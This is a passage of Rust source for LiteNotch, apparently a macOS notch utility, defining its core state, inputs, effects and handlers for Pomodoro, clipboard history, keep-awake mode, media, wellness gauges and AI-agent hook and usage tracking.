    BodyDrink,
    /// One stretching movement: fills the stretch gauge a little.
    BodyStretch,
}

/// A clock jump this long, with the lid shut and closed-lid mode on, means
/// the Mac slept. Shorter ones are clock adjustments.
const LID_SLEEP_MIN_MS: u64 = 60_000;

/// Everything that can happen to the core.
#[derive(Debug, Clone, PartialEq)]
pub enum Input {
    Command(Command),
    /// A session's transcript tail, read for `Effect::ReadActivity`;
    /// `None` when it could not be found or read.
    AgentActivity {
        session_id: String,
        activity: Option<crate::agent::activity::Activity>,
    },
    ClipCaptured(ClipCapture),
    Power(PowerStatus),
    LidResult {
        ok: bool,
    },
    Statusline(String),
    ExternalNotify(NotificationInput),
    /// One assistant message from a session transcript.
    UsageRecord {
        record: UsageRecord,
        day_start_ms: u64,
        day_end_ms: u64,
    },
    /// The transcripts are read afresh from `since_ms`.
    AgentRescan {
        since_ms: u64,
    },
    /// What happened in agent sessions, from the transcripts.
    AgentEvents(Vec<SessionEvent>),
    /// Codex's latest usage limits, read from its session logs.
    CodexLimits(crate::usage::AgentLimits),
    /// What the system reports as playing; `None` when nothing is.
    NowPlaying(Option<NowPlaying>),
    UsageResetToday,
    /// The lid's state, read while closed-lid mode is on.
    Clamshell {
        closed: bool,
        external_display: bool,
    },
    /// Closed-lid mode is on but the Mac is no longer kept awake for it.
    LidLost,
    /// The clock jumped ahead by `gap_ms` while the app was not running: the
    /// Mac was asleep. With closed-lid mode on and the lid shut that means
    /// the mode did not hold.
    Slept {
        gap_ms: u64,
    },
    UtcOffset(i32),
    HooksInstalled(Option<bool>),
    /// Other copies of LiteNotch found in Claude Code's settings, and how
    /// many of them are gone from disk.
    OtherCopies {
        found: u32,
        missing: u32,
    },
    StatuslineInstalled(Option<bool>),
    /// What was found for Codex and Antigravity.
    Connectors(Vec<crate::agent::connector::ConnectorState>),
    /// A notification from the runtime itself (not from the socket).
    OwnNotify(NotificationInput),
    /// The newest release GitHub named (or why it could not be asked).
    UpdateChecked(Result<Release, String>),
    /// What lrclib.net answered for this track.
    LyricsFetched {
        track: crate::lyrics::Track,
        answer: crate::lyrics::Answer,
    },
    /// Seconds since the keyboard or mouse was last used, read because
    /// `Core::wants_idle` asked.
    InputIdle {
        secs: u32,
    },
    Tick,
}

/// Work for the platform layer.
#[derive(Debug, Clone, PartialEq)]
pub enum Effect {
    SetAssertion(AwakeMode),
    EnableLid,
    DisableLid,
    /// Ask GitHub for the newest release; answer with `Input::UpdateChecked`.
    CheckUpdate,
    /// Ask lrclib.net for this track's lyrics; answer with `Input::LyricsFetched`.
    FetchLyrics(crate::lyrics::Track),
    WriteClipboard(String),
    /// Turn the displays off (the lid was just closed in closed-lid mode).
    SleepDisplay,
    /// Play this system alert sound (one of `SOUNDS`).
    PlaySound(&'static str),
    /// Put the image in this file back on the pasteboard.
    WriteClipboardImage(String),
    /// Put text back with the formatting saved in `path`.
    WriteClipboardRich {
        text: String,
        path: String,
    },
    /// Send a transport command to whatever is playing.
    MediaCommand(MediaCommand),
    /// Move the playing track to this many milliseconds.
    MediaSeek(u64),
    /// Answer the hook CLI waiting on this request.
    Resolve(Resolved),
    /// Read the tail of this Claude Code session's transcript; answer with
    /// `Input::AgentActivity`.
    ReadActivity {
        session_id: String,
        /// Also the conversation history (the session's page is open).
        history: bool,
    },
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ActivityKind {
    Idle,
    Approval,
    Banner,
    Pomodoro,
    Media,
    Caffeine,
    Agent,
    Meeting,
    Timer,
    /// An event is about to start; counts down to it.
    Calendar,
    /// A wellbeing peek about no activity in particular (an eye break, a
    /// Move reminder, a line after a break); `value` is the line. Never
    /// ranked: it shows only as a peek.
    Nudge,
    /// Where the user is in their office hours: `ends_at_ms` is the end
    /// and `total_secs` the length, so the shell can draw the percentage.
    Day,
    /// The water or stretch gauge, whichever runs empty first: `title` says
    /// which, `ends_at_ms` is when it is empty and `total_secs` its full
    /// span, so the shell draws the level; standing still (away) there is
    /// no end and `value` is the level ("48%").
    Body,
    /// Two usage-limit gauges (5 hours, a week) of the AI app in front:
    /// `title` names the provider, `gauges` holds the two windows. Never
    /// ranked: it shows only while that app is the frontmost one.
    Usage,
    /// A microphone is in use by some app (`notch.mic_in_use`); no text.
    Mic,
    /// A camera is in use by some app (`notch.camera_in_use`); no text.
    Camera,
    /// Not one this version knows (settings written by a newer one).
    #[serde(other)]
    Unknown,
}

/// What the closed notch shows.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct CompactView {
    pub kind: ActivityKind,
    pub title: String,
    pub value: String,
    /// When set, the shell renders a live countdown to this time.
    pub ends_at_ms: Option<u64>,
    pub total_secs: Option<u32>,
    pub count: u32,
    /// Set while this is a peek: shown for a moment, then the activity
    /// underneath returns.
    pub peek: Option<PeekKind>,
    /// `ActivityKind::Usage` only: the short window, then the long one.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub gauges: Vec<LimitGauge>,
    /// `ActivityKind::Mic` only: a camera is on too and shares its place.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub camera_too: bool,
}

/// One usage-limit window drawn as a gauge in the closed notch.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct LimitGauge {
    /// `5h`, `7d`.
    pub label: String,
    /// 0 to 100; 0 once the window has reset.
    pub used_pct: f32,
    pub resets_at_ms: Option<u64>,
    /// The window's length, so the shell can mark how far through it is.
    pub window_mins: u32,
    /// One character in the ring when the gauges are not a short and a long
    /// window of one account: Antigravity's model groups ("G", "C"). Then
    /// the first gauge goes left and the second right.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub mark: Option<String>,
}

/// One Claude.ai account's last reading (`Command::ClaudeWebUsage`).
#[derive(Debug, Clone, Default, PartialEq)]
struct WebReading {
    five_hour: Option<RateWindow>,
    seven_day: Option<RateWindow>,
    updated_ms: u64,
    error: Option<String>,
}

/// Bundle ids of the Claude desktop app.
pub const CLAUDE_APPS: [&str; 1] = ["com.anthropic.claudefordesktop"];
/// Terminals and editors where Claude Code (or Codex) usually runs: with
/// one in front, the gauges show even before a session there has sent a
/// hook (sessions are forgotten when LiteNotch restarts).
pub const TERMINAL_APPS: [&str; 12] = [
    "com.apple.Terminal",
    "com.googlecode.iterm2",
    "com.mitchellh.ghostty",
    "com.github.wez.wezterm",
    "dev.warp.Warp-Stable",
    "net.kovidgoyal.kitty",
    "org.alacritty",
    "co.zeit.hyper",
    "com.microsoft.VSCode",
    "com.todesktop.230313mzl4w4u92",
    "dev.zed.Zed",
    "com.jetbrains.intellij",
];

/// Bundle ids of OpenAI's apps that run Codex (ChatGPT.app ships as
/// `com.openai.codex`).
pub const CODEX_APPS: [&str; 2] = ["com.openai.codex", "com.openai.chat"];
/// Antigravity's permission preset that runs every command unasked.
pub const ANTIGRAVITY_TURBO: &str = "AGENT_PERMISSION_PRESET_TURBO";

/// Antigravity's own app.
pub const ANTIGRAVITY_APPS: [&str; 1] = ["com.google.antigravity"];

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct PomodoroView {
    pub phase: Phase,
    pub run_state: RunState,
    /// Remaining time while not running; while running use `ends_at_ms`.
    pub remaining_secs: u32,
    pub total_secs: u32,
    pub ends_at_ms: Option<u64>,
    pub round: u32,
    pub rounds_before_long: u32,
    pub completed_today: u32,
    pub focus_secs_today: u64,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct MediaView {
    pub app: String,
    pub title: String,
    pub artist: String,
    pub album: String,
    pub playing: bool,
    pub duration_ms: Option<u64>,
    /// Position at `position_at_ms`; the shell extrapolates while playing.
    pub position_ms: Option<u64>,
    pub position_at_ms: u64,
    pub controllable: bool,
    /// Image file of the artwork, when the playing app provides one.
    pub artwork_path: Option<String>,
    /// When this track started playing (a new title or artist), as far as
    /// LiteNotch saw. Home's Auto card gives music a minute from here.
    pub changed_at_ms: Option<u64>,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct ClipView {
    pub id: u64,
    pub kind: ClipKind,
    pub preview: String,
    pub source_app: Option<String>,
    pub created_ms: u64,
    pub pinned: bool,
    /// For an image: the file holding it, for a thumbnail.
    pub image_path: Option<String>,
    /// Text copied with formatting, which a plain copy leaves out.
    pub rich: bool,
    /// For files: the first few paths.
    pub files: Vec<String>,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct ClipboardView {
    pub items: Vec<ClipView>,
    pub total: usize,
    pub query: String,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct InboxView {
    pub banner: Option<Notification>,
    pub history: Vec<Notification>,
    pub unread: usize,
    pub dnd: bool,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct AgentsView {
    pub sessions: Vec<AgentSession>,
    /// What `agent_activity` read, by session id (Claude Code sessions only;
    /// a session missing here has not been read or could not be).
    #[serde(default, skip_serializing_if = "std::collections::BTreeMap::is_empty")]
    pub activity: std::collections::BTreeMap<String, crate::agent::activity::Activity>,
    pub pending: Vec<PermissionRequest>,
    /// Whether the Claude Code hooks are registered; `None` if unknown.
    pub hooks_installed: Option<bool>,
    /// Whether Claude Code's status line goes through LiteNotch, which is
    /// what brings the usage limits; `None` if unknown.
    pub statusline_installed: Option<bool>,
    /// Other copies of LiteNotch (a test build, an old location) that are
    /// also registered with Claude Code and so run on every event too.
    pub other_copies: u32,
    /// How many of those no longer exist on disk.
    pub other_copies_missing: u32,
    /// Codex and Antigravity: whether each is there and connected.
    #[serde(default)]
    pub connectors: Vec<crate::agent::connector::ConnectorView>,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct CaffeineView {
    pub mode: AwakeMode,
    pub lid: LidState,
    pub until_ms: Option<u64>,
    pub guard: Option<String>,
}

/// What one closed notch shows: the first activity and, with two places,
/// the second.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct CompactPair {
    pub compact: CompactView,
    pub compact_secondary: Option<CompactView>,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct ViewModel {
    pub compact: CompactView,
    /// A second running activity to show beside `compact`.
    pub compact_secondary: Option<CompactView>,
    /// While `compact` is the usage gauges: what the other displays show
    /// (the ranking without them), so only the display of the app in front
    /// carries the gauges. `None` otherwise.
    pub compact_elsewhere: Option<CompactPair>,
    /// An agent is waiting for the user: the closed notch shows a dot.
    pub waiting: bool,
    /// How many sessions wait, for the count beside the dot: set only with
    /// `notch.waiting_count` on and more than one, else 0.
    #[serde(default)]
    pub waiting_count: u32,
    /// Something needs the user now (approval or banner): open the notch.
    pub attention: bool,
    pub pomodoro: PomodoroView,
    pub media: Option<MediaView>,
    pub clipboard: ClipboardView,
    pub inbox: InboxView,
    pub agents: AgentsView,
    pub usage: UsageSnapshot,
    pub caffeine: CaffeineView,
    pub meeting: MeetingView,
    pub timer: TimerView,
    pub calendar: CalendarView,
    /// Today's office hours, on a working day with the feature on.
    pub day: Option<DayView>,
    /// The water and stretch gauges, while either is on.
    pub body: Option<BodyView>,
    /// The user's own numbers, while wellness is on.
    pub wellness: Option<WellnessView>,
    /// Days of wellness history kept, on or off, for "Delete history".
    pub wellness_kept: u32,
    /// Colours picked from the screen, newest first.
    pub colors: Vec<String>,
    pub analytics: Vec<FeatureCount>,
    pub update: UpdateView,
    /// Only while the lyrics view is on screen.
    pub lyrics: Option<crate::lyrics::LyricsView>,
    pub settings: Settings,
}

pub struct Core {
    settings: Settings,
    pomodoro: Pomodoro,
    clipboard: ClipboardHistory,
    notify: NotificationCenter,
    caffeine: Caffeine,
    media: Media,
    lyrics: crate::lyrics::Lyrics,
    agents: Agents,
    usage: Usage,
    meeting: Meeting,
    calendar: Calendar,
    /// Makes each captured banner's group unique.
    system_seq: u64,
    /// A timer or a pomodoro phase ended since the last effects went out.
    ended: bool,
    /// Waiting sessions the user has since gone to; they no longer count
    /// for the dot until they wait again.
    attended: std::collections::BTreeSet<String>,
    /// Steps and last reply per session, in memory only (commands can hold
    /// secrets), and the session whose page is open.
    activity: std::collections::BTreeMap<String, crate::agent::activity::Activity>,
    activity_open: Option<String>,
    timer: Countdown,
    colors: Vec<String>,
    /// The lid is closed with no external display.
    lid_shut: bool,
    /// The assertion keep-awake asked for; with the lid shut a display
    /// assertion is lowered to a system one.
    wanted_assertion: AwakeMode,
    analytics: Analytics,
    utc_offset_secs: i32,
    clip_query: String,
    dnd: bool,
    /// Highest alert level already raised per usage window (5 h, 7 d).
    usage_alerted: [u8; 2],
    hooks_installed: Option<bool>,
    other_copies: (u32, u32),
    /// Bundle id of the frontmost app, from the shell. Not saved.
    front_app: Option<String>,
    /// The front tab's device, when the shell could tell; memory only.
    front_tty: Option<String>,
    front_window: Option<String>,
    /// Claude.ai readings by account id. Not saved.
    web_usage: BTreeMap<String, WebReading>,
    /// The desktop app's own status line, if it runs one. Not saved.
    desktop_status: Option<WebReading>,
    /// The usage endpoint's answer for Claude Code's login. Not saved.
    oauth_usage: Option<WebReading>,
    /// Antigravity's permission preset, as last read; memory only.
    antigravity_preset: Option<String>,
    statusline_installed: Option<bool>,
    connectors: Vec<crate::agent::connector::ConnectorView>,
    dirty: bool,
    peek: Option<Peek>,
    /// Time left on each countdown (`Clock`) at the last settle, so a peek
    /// fires once when a mark is crossed.
    clock_seen: [Option<u64>; 2],
    /// A peek waiting for a wellbeing peek to finish.
    peek_next: Option<Peek>,
    /// The last battery reading: (percent, plugged in).
    power: Option<(u8, bool)>,
    /// The default output device's name, once the shell has said.
    audio_output: Option<String>,
    /// The hottest thermal level since the Mac was last cool.
    heat: Option<ThermalLevel>,
    /// A microphone is running, as the shell last said.
    mic_in_use: bool,
    /// A camera is running, as the shell last said.
    camera_in_use: bool,
    /// The screen is locked or asleep (from the shell).
    away: bool,
    /// Start of the current eye-break interval (screen time).
    eye_since: Option<u64>,
    /// The water and stretch gauges.
    body: Body,
    /// The last time seen, for the levels in `persisted`.
    settled_ms: u64,
    /// When the playing track last changed (`MediaView::changed_at_ms`).
    track_at: Option<u64>,
    /// When a break completed, while its line waits for the banner to go.
    quote_due: Option<u64>,
    /// Gauge marks passed in a quiet meeting, still to be said.
    held_gauges: Vec<Which>,
    /// The next local midnight while day progress is on, when today's
    /// office hours change.
    day_wake: Option<u64>,
    /// The next reset of a usage gauge shown, so the gauge drops to 0 %
    /// when its window resets even with no new reading.
    usage_wake: Option<u64>,
    update: Update,
    /// A still-working check is due: the runtime reads the idle time.
    idle_wanted: bool,
    /// Still-working reminders given in the current break.
    break_nags: u8,
    wellness: Wellness,
}

impl Default for Core {
    fn default() -> Self {
        Self::new(Persisted::default())
    }
}

/// `5 min`, `1 h 30 min`, `45 s`.
fn duration_label(secs: u32) -> String {
    let (h, m, s) = (secs / 3600, secs / 60 % 60, secs % 60);
    match (h, m, s) {
        (0, 0, s) => format!("{s} s"),
        (0, m, 0) => format!("{m} min"),
        (0, m, s) => format!("{m} min {s} s"),
        (h, 0, _) => format!("{h} h"),
        (h, m, _) => format!("{h} h {m} min"),
    }
}

fn mmss(secs: u32) -> String {
    format!("{}:{:02}", secs / 60, secs % 60)
}

fn phase_label(phase: Phase) -> &'static str {
    match phase {
        Phase::Idle => "Pomodoro",
        Phase::Focus => "Focus",
        Phase::ShortBreak => "Break",
        Phase::LongBreak => "Long break",
    }
}

impl Core {
    /// Builds the core from what was saved last time (or defaults).
    pub fn new(saved: Persisted) -> Self {
        let Persisted {
            settings,
            pomodoro: stats,
            analytics,
            clipboard,
            meeting,
            colors,
            timer_secs,
            wellness,
            gauges,
            ..
        } = saved;
        // A Move reminder saved by an earlier version becomes both gauges.
        let body = match settings.peek.move_mins {
            0 => settings.body.clone().normalized(),
            mins if settings.body == BodyConfig::default() => BodyConfig::from_move(mins),
            _ => settings.body.clone().normalized(),
        };
        let settings = Settings {
            notch: settings.notch.clone().normalized(),
            sound: settings.sound.clone().normalized(),
            day: settings.day.clone().normalized(),
            peek: settings.peek.clone().sanitized(),
            mac: settings.mac.clone().normalized(),
            eq: settings.eq.clone().normalized(),
            mixer: settings.mixer.clone().normalized(),
            keyboard: settings.keyboard.clone().normalized(),
            tab_bar: settings.tab_bar.clone().normalized(),
            home: settings.home.clone().normalized(settings.day.home_card),
            body,
            ..settings
        };
        let wellness = Wellness::from_persisted(settings.wellness.clone(), wellness);
        let mut pomodoro = Pomodoro::new(settings.pomodoro.clone());
        pomodoro.restore_stats(stats);
        let mut body = Body::default();
        // Not counting yet: there is no time here, and counting from 0 (1970)
        // emptied the gauges at once. The first settle starts them at the
        // real time.
        body.set_config(&settings.body, false, 0);
        if let Some(gauges) = gauges {
            body.restore(gauges);
        }
        let clipboard = match clipboard.filter(|_| settings.general.persist_clipboard) {
            Some(saved) => ClipboardHistory::from_persisted(settings.clipboard.clone(), saved),
            None => ClipboardHistory::new(settings.clipboard.clone()),
        };
        Core {
            utc_offset_secs: settings.pomodoro.utc_offset_secs,
            pomodoro,
            clipboard,
            notify: NotificationCenter::new(settings.notify.clone()),
            caffeine: Caffeine::new(settings.caffeine.clone()),
            media: Media::new(),
            lyrics: Default::default(),
            agents: Agents::new(settings.agent.clone()),
            usage: Usage::new(),
            meeting: Meeting::from_saved(meeting),
            calendar: Calendar::new(settings.calendar.clone()),
            timer: Countdown::new(timer_secs.unwrap_or(300)),
            system_seq: 0,
            ended: false,
            attended: std::collections::BTreeSet::new(),
            activity: std::collections::BTreeMap::new(),
            activity_open: None,
            lid_shut: false,
            wanted_assertion: AwakeMode::Off,
            colors: colors
                .iter()
                .filter_map(|c| normalize_hex(c))
                .take(MAX_COLORS)
                .collect(),
            analytics: Analytics::from_persisted(settings.analytics.clone(), analytics),
            settings,
            clip_query: String::new(),
            dnd: false,
            usage_alerted: [0; 2],
            hooks_installed: None,
            other_copies: (0, 0),
            front_app: None,
            front_tty: None,
            front_window: None,
            web_usage: BTreeMap::new(),
            desktop_status: None,
            oauth_usage: None,
            antigravity_preset: None,
            statusline_installed: None,
            connectors: Vec::new(),
            dirty: false,
            peek: None,
            clock_seen: [None; 2],
            peek_next: None,
            power: None,
            audio_output: None,
            heat: None,
            mic_in_use: false,
            camera_in_use: false,
            away: false,
            eye_since: None,
            body,
            settled_ms: 0,
            track_at: None,
            quote_due: None,
            held_gauges: Vec::new(),
            day_wake: None,
            usage_wake: None,
            update: Update::default(),
            idle_wanted: false,
            break_nags: 0,
            wellness,
        }
    }

    pub fn persisted(&self) -> Persisted {
        Persisted {
            version: PERSIST_VERSION,
            settings: self.settings.clone(),
            pomodoro: self.pomodoro.stats(),
            analytics: self.analytics.to_persisted(),
            clipboard: self
                .settings
                .general
                .persist_clipboard
                .then(|| self.clipboard.to_persisted()),
            meeting: Some(self.meeting.saved()),
            colors: self.colors.clone(),
            timer_secs: Some(self.timer.duration_secs()),
            wellness: self.wellness.to_persisted(),
            gauges: self.body.saved(),
        }
    }

    /// True once since the last call if something worth saving changed.
    pub fn take_dirty(&mut self) -> bool {
        std::mem::take(&mut self.dirty)
    }

    /// Whether the clipboard history would keep this copy (see
    /// `ClipboardHistory::would_keep`).
    pub fn clip_would_keep(&self, capture: &ClipCapture) -> bool {
        self.clipboard.would_keep(capture)
    }

    /// Files (images, formatting) the clipboard history refers to.
    pub fn clip_file_paths(&self) -> Vec<String> {
        self.clipboard.file_paths()
    }

    pub fn settings(&self) -> &Settings {
        &self.settings
    }

    /// Whether the platform should keep watching the battery.
    pub fn wants_power_updates(&self) -> bool {
        let snap = self.caffeine.snapshot(0);
        snap.mode != AwakeMode::Off || snap.lid != LidState::Off
    }

    /// Earliest time at which `Input::Tick` will change something.
    pub fn next_deadline(&self) -> Option<u64> {
        [
            self.pomodoro.next_deadline(),
            self.caffeine.next_deadline(),
            self.notify.next_deadline(),
            self.agents.next_deadline(),
            self.meeting.next_deadline(),
            self.timer.next_deadline(),
            self.calendar.next_deadline(),
            self.peek_deadline(),
            self.day_wake,
            self.usage_wake,
            self.wellness.next_deadline(),
            self.update
                .next_deadline(self.settings.general.check_updates),
        ]
        .into_iter()
        .flatten()
        .min()
    }

    fn count(&mut self, feature: Feature, now: u64) {
        if self
            .analytics
            .record(feature, day_index(now, self.utc_offset_secs))
        {
            self.dirty = true;
        }
    }

    pub fn apply(&mut self, input: Input, now: u64) -> Vec<Effect> {
        let mut fx = Vec::new();
        // Catch up first: after the Mac wakes, the user's click can arrive
        // before any tick, and must act on the state as of now (a focus that
        // ended during sleep is complete, not "skipped").
        self.settle(now, &mut fx);
        match input {
            Input::Command(cmd) => self.command(cmd, now, &mut fx),
            Input::AgentActivity {
                session_id,
                activity,
            } => match activity {
                Some(mut a) if self.agents.sessions().iter().any(|s| s.id == session_id) => {
                    // A read that finished after its page closed keeps no history.
                    if self.activity_open.as_deref() != Some(session_id.as_str()) {
                        a.history.clear();
                        a.history_cut = false;
                    }
                    self.activity.insert(session_id, a);
                }
                _ => {
                    self.activity.remove(&session_id);
                }
            },
            Input::ClipCaptured(capture) => {
                self.clipboard.capture(capture, now);
                self.dirty |= self.settings.general.persist_clipboard;
            }
            Input::Power(status) => {
                let effects = self.caffeine.on_power(status, now);
                self.caffeine_effects(effects, now, &mut fx);
            }
            Input::LidResult { ok } => {
                let effects = self.caffeine.lid_result(ok, now);
                // A pending enable failed (the password prompt was cancelled):
                // turn the saved choice off too, or its switch stays on.
                let failed = !ok && !effects.is_empty();
                self.caffeine_effects(effects, now, &mut fx);
                if failed && self.settings.caffeine.lid_closed {
                    let mut settings = self.settings.clone();
                    settings.caffeine.lid_closed = false;
                    self.set_settings(settings, now, &mut fx);
                }
            }
            Input::LidLost => {
                let effects = self.caffeine.lid_lost();
                self.caffeine_effects(effects, now, &mut fx);
            }
            Input::Slept { gap_ms } => {
                if gap_ms >= LID_SLEEP_MIN_MS && self.lid_shut {
                    let effects = self.caffeine.lid_slept();
                    self.caffeine_effects(effects, now, &mut fx);
                    // The mode is off now: stop counting the lid as shut.
                    self.clamshell(true, false, &mut fx);
                }
            }
            Input::Statusline(json) => {
                // The desktop app may be signed in to another account: its
                // status line, if it ever runs one, is kept apart. Not seen
                // in practice: the desktop app runs no status line today.
                let from_desktop = serde_json::from_str::<serde_json::Value>(&json)
                    .ok()
                    .and_then(|v| {
                        v.get(crate::usage::SOURCE_KEY)?
                            .as_str()
                            .map(|s| s == "desktop")
                    })
                    .unwrap_or(false);
                if from_desktop {
                    if let Some((five, seven)) = crate::usage::statusline_windows(&json) {
                        self.desktop_status = Some(WebReading {
                            five_hour: five,
                            seven_day: seven,
                            updated_ms: now,
                            error: None,
                        });
                    }
                } else if self.usage.on_statusline(&json, now).is_ok() {
                    self.usage_alerts(now);
                }
            }
            Input::ExternalNotify(input) => self.external_notify(input, now),
            Input::UsageRecord {
                record,
                day_start_ms,
                day_end_ms,
            } => {
                self.usage.ingest(&record, day_start_ms, day_end_ms);
                // Antigravity's prompts are not read, so its tokens would
                // count as the other agents' output per touch.
                if record.agent != crate::usage::UsageAgent::Antigravity {
                    let (key, at, output) = (record.key, record.ts_ms, record.output);
                    self.dirty |=
                        (self.wellness).agent_tokens(key, at, output, self.utc_offset_secs);
                }
            }
            Input::AgentRescan { since_ms } => {
                self.dirty |= self.wellness.agent_rescan(since_ms, self.utc_offset_secs);
            }
            Input::AgentEvents(events) => {
                self.dirty |= self.wellness.agent_events(&events, self.utc_offset_secs);
            }
            Input::NowPlaying(playing) => {
                let enabled = self.settings.media.enabled;
                if self.media.set(playing.filter(|_| enabled)) {
                    self.track_changed(now);
                    self.track_at = Some(now);
                }
            }
            Input::CodexLimits(mut limits) => {
                // A reading dated in the future (a bad line, a wrong clock)
                // would otherwise hold off every later one until restart.
                limits.updated_ms = limits.updated_ms.min(now.saturating_add(60_000));
                self.usage.set_codex_limits(limits);
            }
            Input::UsageResetToday => self.usage.reset_today(),
            Input::Clamshell {
                closed,
                external_display,
            } => {
                if !closed && self.lid_shut {
                    let effects = self.caffeine.lid_opened(now);
                    self.caffeine_effects(effects, now, &mut fx);
                }
                self.clamshell(closed, external_display, &mut fx);
                if self.lid_shut {
                    self.caffeine.lid_closed(now);
                }
            }
            Input::UtcOffset(secs) => self.set_utc_offset(secs),
            Input::HooksInstalled(state) => self.hooks_installed = state,
            Input::OtherCopies { found, missing } => {
                self.other_copies = (found, missing.min(found))
            }
            Input::StatuslineInstalled(state) => self.statusline_installed = state,
            Input::Connectors(found) => {
                self.connectors = found
                    .iter()
                    .filter_map(crate::agent::connector::ConnectorView::from_state)
                    .collect()
            }
            Input::OwnNotify(input) => self.post(input, now),
            Input::UpdateChecked(answer) => self.update_checked(answer, now),
            Input::LyricsFetched { track, answer } => self.lyrics.answer(track, answer, now),
            Input::InputIdle { secs } => {
                let effects = self.caffeine.on_idle(secs, now);
                self.caffeine_effects(effects, now, &mut fx);
                self.input_idle(secs, now);
            }
            Input::Tick => {}
        }
        self.settle(now, &mut fx);
        self.chime(&mut fx);
        let track = self.media.active().and_then(crate::lyrics::Track::of);
        if let Some(t) = self.lyrics.wanted(track, self.settings.media.lyrics, now) {
            fx.push(Effect::FetchLyrics(t));
        }
        fx
    }

    /// Handles one Claude Code hook payload. `Pending` means the caller must
    /// hold the hook open until an `Effect::Resolve` for that request appears.
    pub fn hook(&mut self, json: &str, now: u64) -> (HookOutcome, Vec<Effect>) {
        let mut fx = Vec::new();
        let Ok(mut event) = HookEvent::parse(json) else {
            return (HookOutcome::Ack, fx);
        };
        // Antigravity's Turbo preset runs every command without asking, so
        // holding one for the notch only got in the way: it is shown as
        // activity and answered at once (the CLI then lets Antigravity's
        // own policy run it). Any other preset, or none read yet: held.
        if event.kind == HookKind::PermissionRequest
            && event.session_id.starts_with("antigravity:")
            && self.antigravity_preset.as_deref() == Some(ANTIGRAVITY_TURBO)
        {
            event.kind = HookKind::PreToolUse;
        }
        self.settle(now, &mut fx);
        let outcome = self.agents.on_hook(&event, now);
        // Whatever the session does next, the user's last visit is over; and
        // sessions that are gone need no record.
        self.attended.remove(&event.session_id);
        let sessions = self.agents.sessions();
        self.attended
            .retain(|id| sessions.iter().any(|s| s.id == *id));
        self.activity
            .retain(|id, _| sessions.iter().any(|s| s.id == *id));
        if self.activity_open.as_deref() == Some(event.session_id.as_str())
            && sessions.iter().any(|s| s.id == event.session_id)
        {
            fx.push(Effect::ReadActivity {
                session_id: event.session_id.clone(),
                history: true,
            });
        }
        if !self.settings.agent.enabled {
            return (outcome, fx);
        }
        let project = self
            .agents
            .sessions()
            .iter()
            .find(|s| s.id == event.session_id)
            .map(|s| s.project.clone())
            .filter(|p| !p.is_empty())
            .unwrap_or_else(|| "Agent".to_string());
        match (&event.kind, &outcome) {
            (HookKind::PermissionRequest, HookOutcome::Pending(_)) => {
                self.count(Feature::AgentRequest, now);
            }
            (HookKind::Stop, _) => {
                let body = event
                    .last_assistant_message
                    .as_deref()
                    .unwrap_or("Ready for your next prompt.");
                self.post(
                    NotificationInput {
                        source: "agent".into(),
                        title: format!("{project} finished"),
                        body: truncate_chars(&sanitize(body), 160),
                        priority: Priority::Normal,
                        group: Some(format!("agent-{}", event.session_id)),
                        ttl_secs: None,
                    },
                    now,
                );
            }
            (HookKind::Notification, _)
                if matches!(
                    event.notification_type.as_deref(),
                    Some("idle_prompt") | Some("agent_needs_input")
                ) =>
            {
                let body = event.message.as_deref().unwrap_or("Waiting for you.");
                self.post(
                    NotificationInput {
                        source: "agent".into(),
                        title: format!("{project} needs input"),
                        body: truncate_chars(&sanitize(body), 160),
                        // Not High: it waits for the break during a focus
                        // session, and the notch's dot shows it meanwhile.
                        priority: Priority::Normal,
                        group: Some(format!("agent-{}", event.session_id)),
                        ttl_secs: None,
                    },
                    now,
                );
            }
            _ => {}
        }
        self.settle(now, &mut fx);
        self.chime(&mut fx);
        (outcome, fx)
    }

    /// One sound for whatever ended in this step (a timer and a phase at
    /// the same instant still make one), if the user wants it.
    fn chime(&mut self, fx: &mut Vec<Effect>) {
        if std::mem::take(&mut self.ended) && self.settings.sound.enabled {
            if let Some(name) = known_sound(&self.settings.sound.name) {
                fx.push(Effect::PlaySound(name));
            }
        }
    }

    fn command(&mut self, cmd: Command, now: u64, fx: &mut Vec<Effect>) {
        match cmd {
            Command::PomodoroToggle => {
                let was_stopped = self.pomodoro.snapshot(now).run_state == RunState::Stopped;
                let events = self.pomodoro.toggle(now);
                if was_stopped {
                    self.count(Feature::PomodoroStart, now);
                }
                self.pomodoro_events(events, now);
            }
            Command::SoundPreview { name } => {
                if let Some(name) = known_sound(&name) {
                    fx.push(Effect::PlaySound(name));
                }
            }
            Command::PomodoroPause => {
                if self.pomodoro.is_focus_running() {
                    let events = self.pomodoro.toggle(now);
                    self.pomodoro_events(events, now);
                }
            }
            Command::PomodoroSkip => {
                let events = self.pomodoro.skip(now);
                if !events.is_empty() {
                    self.count(Feature::PomodoroSkip, now);
                }
                self.pomodoro_events(events, now);
            }
            Command::PomodoroReset => {
                let events = self.pomodoro.reset();
                self.pomodoro_events(events, now);
            }
            Command::ClipCopy { id } => {
                if let Some(item) = self.clipboard.get(id) {
                    // Files are kept as their paths, so copying them back
                    // yields text; images come back from their saved file.
                    fx.push(match (&item.image_path, &item.rich_path) {
                        (Some(path), _) => Effect::WriteClipboardImage(path.clone()),
                        (None, Some(path)) => Effect::WriteClipboardRich {
                            text: item.text.clone(),
                            path: path.clone(),
                        },
                        (None, None) => Effect::WriteClipboard(item.text.clone()),
                    });
                    self.count(Feature::ClipboardCopy, now);
                }
            }
            Command::ClipPin { id, pinned } => {
                if self.clipboard.set_pinned(id, pinned) {
                    self.count(Feature::ClipboardPin, now);
                    self.dirty |= self.settings.general.persist_clipboard;
                }
            }
